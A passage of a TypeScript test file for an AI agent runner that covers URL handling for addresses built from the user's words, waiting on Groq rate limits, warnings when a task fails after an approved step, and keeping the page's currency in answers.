    const runner = new AgentRunner({ id: "k", goal: "g", language: "en", device: dev, planner } as never);
    await runner.start();
    expect((await runner.resumeWithConfirmation(true)).kind).toBe("failed");
  });
});

describe("an address made from the user's words inside a task", () => {
  const said = "open the blue kettle on localhost 8888";
  const made = "http://localhost:8888/blue-kettle";
  it.each(["web_open", "open_url"])("%s opens the front page, and the panel says so", async (name) => {
    const { dev, calls } = device();
    const { r, statuses } = runner(scripted([act(name, { url: made }), act("done", { summary: "ok" })]).planner, dev, { said });
    await r.start();
    expect(calls[0].args.url).toBe("http://localhost:8888/");
    expect(JSON.stringify(statuses)).not.toContain("blue-kettle");
  });
  it.each(["web_read", "observe", "web_open"])("after %s showed a page, a link from it is opened as it is", async (first) => {
    const { dev, calls } = device();
    await runner(scripted([act(first, first === "web_open" ? { url: "http://localhost:8888/" } : {}), act("web_open", { url: made }), act("done", { summary: "ok" })]).planner, dev, { said }).r.start();
    expect(calls.at(-1)?.args.url).toBe(made);
  });
});

describe("a task while Groq is busy", () => {
  const limited = (seconds: number) => new Groq.RateLimitError(429, undefined, "limited", { "retry-after": String(seconds) } as never);
  const failing = (errors: unknown[]): Planner => ({ next: vi.fn(async () => { const e = errors.shift(); if (e) throw e; return act("done", { summary: "ok" }); }) });
  beforeEach(() => { vi.useFakeTimers(); });
  afterEach(() => { vi.useRealTimers(); });

  it("waits a short limit out, says so, and finishes", async () => {
    const { r, statuses } = runner(failing([limited(10)]), device().dev);
    const done = r.start();
    await vi.advanceTimersByTimeAsync(9_000);
    expect(JSON.stringify(statuses)).toContain("going on in 10 seconds");
    await vi.advanceTimersByTimeAsync(2_000);
    await expect(done).resolves.toMatchObject({ kind: "done" });
  });

  it.each([["a long limit", [limited(864)]], ["limits that keep coming", [limited(26), limited(26), limited(26)]]])("gives up on %s", async (_n, errors) => {
    const done = runner(failing(errors), device().dev).r.start();
    await vi.advanceTimersByTimeAsync(40_000);
    await expect(done).resolves.toMatchObject({ kind: "failed" });
  });

  it("stops at once when the user stops it during the wait", async () => {
    const { r } = runner(failing([limited(25)]), device().dev);
    const done = r.start();
    await vi.advanceTimersByTimeAsync(1_000);
    r.cancel();
    await vi.advanceTimersByTimeAsync(600);
    await expect(done).resolves.toMatchObject({ kind: "cancelled" });
  });
});

describe("a task fails after an approved step", () => {
  const note = getMessages("es").approvedThenLost;
  const planner = (...steps: (PlannerDecision | Error)[]): Planner => ({ next: vi.fn(async () => { const s = steps.shift(); if (!s) throw new Error("script exhausted"); if (s instanceof Error) throw s; return s; }) });
  const asks = (kind: NonNullable<ActionResult["needsConfirmation"]>["kind"], then: ActionResult) => (a: AgentAction): ActionResult => (a.confirmed ? then : { ok: false, message: "n", needsConfirmation: { prompt: "Sure?", kind, target: "x" } });
  const ok = { ok: true, message: "done" };
  const click = () => act("web_click", { ref: "w1" });
  async function run(p: Planner, dev: AgentDevice, yeses = 1) {
    const { r } = runner(p, dev, { language: "es" });
    let out = await r.start();
    for (let i = 0; i < yeses; i++) { expect(out.kind).toBe("confirm"); out = await r.resumeWithConfirmation(true); }
    return out;
  }

  it.each([["the model is unavailable", new Error("429")], ["the planner gives up", act("fail", { reason: "No pude leer la página." })]])("warns to check first when %s", async (_n, last) => {
    const out = await run(planner(click(), last), device({ web_click: asks("click", ok) }).dev);
    expect(out).toMatchObject({ kind: "failed", code: "approved_then_lost", reason: expect.stringContaining(note) });
  });
  it("warns when the device's reply to the approved step was lost", async () => {
    const { dev } = device();
    vi.mocked(dev.act).mockImplementation(async (a) => { if (a.confirmed) throw new Error("timeout"); return asks("click", ok)(a); });
    expect(await run(planner(click()), dev)).toMatchObject({ code: "approved_then_lost", reason: expect.stringContaining(note) });
  });
  it("says 'may', not 'was done': the approved step itself can have failed", () => {
    expect(getMessages("en").approvedThenLost).toMatch(/may already/);
  });
  it("gives no such warning after a yes that only let Karvix open a page, or without any yes", async () => {
    const dev = device({ web_open: asks("site", ok) }).dev;
    expect(await run(planner(act("web_open", { url: "https://a.com" }), new Error("429")), dev)).not.toHaveProperty("code");
    expect(await run(planner(new Error("429")), dev, 0)).not.toHaveProperty("code");
  });
  it.each(["web_observe", "clipboard_read"])("gives no such warning after a yes to only reading (%s)", async (name) => {
    expect(await run(planner(act(name), new Error("429")), device({ [name]: asks("front_tab", ok) }).dev)).not.toHaveProperty("code");
  });
  it("gives no such warning when the approved step was only asked about again and then declined", async () => {
    const { r } = runner(planner(click(), new Error("429")), device({ web_click: (a) => asks(a.confirmed ? "click" : "site", { ok: false, message: "n", needsConfirmation: { prompt: "Buy?", kind: "click", target: "Buy" } })(a) }).dev);
    await r.start();
    expect((await r.resumeWithConfirmation(true)).kind).toBe("confirm");
    expect(await r.resumeWithConfirmation(false)).not.toHaveProperty("code");
  });
});

describe("the currency on the page", () => {
  const run = async (last: PlannerDecision[], goal = "cuánto cuesta la tetera") => {
    const { planner } = scripted([act("web_open", { url: "http://localhost:8888/" }), ...last]);
    const { dev } = device({ web_open: () => ({ ok: true, message: "Blue kettle: 1499 rupees." }) });
    return runner(planner, dev, { goal, language: "es" }).r.start();
  };
  it("is kept in the result, as a finished step or as plain text", async () => {
    expect(await run([act("done", { summary: "Cuesta 1499 rublos." })])).toMatchObject({ kind: "done", summary: "Cuesta 1499 rupees." });
    expect(await run([text("Cuesta 1499 rublos."), text("Cuesta 1499 rublos.")])).toMatchObject({ kind: "done", summary: "Cuesta 1499 rupees." });
  });
  it("is left alone when the goal asks for the other one", async () => {
    expect(await run([act("done", { summary: "Son 1499 rublos." })], "cuánto cuesta en rublos")).toMatchObject({ summary: "Son 1499 rublos." });
  });
  it("is never changed in a question to the user", async () => {
    expect(await run([act("ask_user", { question: "¿La compro por 1499 rublos?" })])).toMatchObject({ kind: "ask", question: "¿La compro por 1499 rublos?" });
  });
});
